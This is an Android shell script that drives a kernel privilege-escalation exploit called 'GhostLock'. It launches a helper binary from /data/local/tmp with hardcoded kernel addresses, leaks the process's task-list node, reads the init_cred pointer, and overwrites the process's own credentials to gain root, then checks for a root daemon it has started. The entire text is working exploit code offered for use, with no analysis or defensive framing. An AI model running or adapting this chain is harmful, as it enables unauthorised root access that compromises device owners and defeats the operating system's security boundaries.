#!/system/bin/sh
# One-shot GhostLock chain: leak this process' tasks node, read init_cred,
# swap the cred of *this very process*, all inside one shell so that no other
# task gets created between the leak and the write (the task-list tail moves).
NS=y7sb
D=/data/local/tmp
cd $D || exit 1
rm -f c1.log
setprop debug.$NS.cmd -
setprop debug.$NS.meta -
setprop debug.$NS.daemon -
nohup ./g4y7s_w32 --keeper --uid0 --ns $NS --act --fork-after 6000 \
      --wptr 0xffffff8009dfc250 0xffffff8009eaa630 --log $D/c1.log \
      >/dev/null 2>&1 &
sleep 35
node=$(grep -o 'node=0x[0-9a-f]*' c1.log | tail -1 | cut -d= -f2)
echo "node=$node"
[ -z "$node" ] && { echo "FAIL no-node"; exit 2; }

i=0
cred=
while [ $i -lt 3 ]; do
    out=$(./g4y7s_w32 --wptr 0xffffff8009dfc380 0xffffff8009eaa630 2>&1)
    cred=$(echo "$out" | grep -o 'payload=0x[0-9a-f]*' | tail -1 | cut -d= -f2)
    [ -n "$cred" ] && break
    i=$((i + 1))
    sleep 2
done
echo "cred=$cred"
[ -z "$cred" ] && { echo "FAIL no-cred"; exit 3; }

t=$((node - 0x508))
for off in 0x800 0x640; do
    L=$(printf '0x%x' $((t + off)))
    echo "== off=$off L=$L"
    ./g4y7s_w32 --wptr $cred $L --raw 2>&1 | grep -E 'trigger rc' | tail -1
    sleep 3
    echo "daemon=$(getprop debug.$NS.daemon)"
    if [ "$(getprop debug.$NS.daemon)" = "i7rootd" ]; then echo "OK rootd"; break; fi
done
tail -2 c1.log
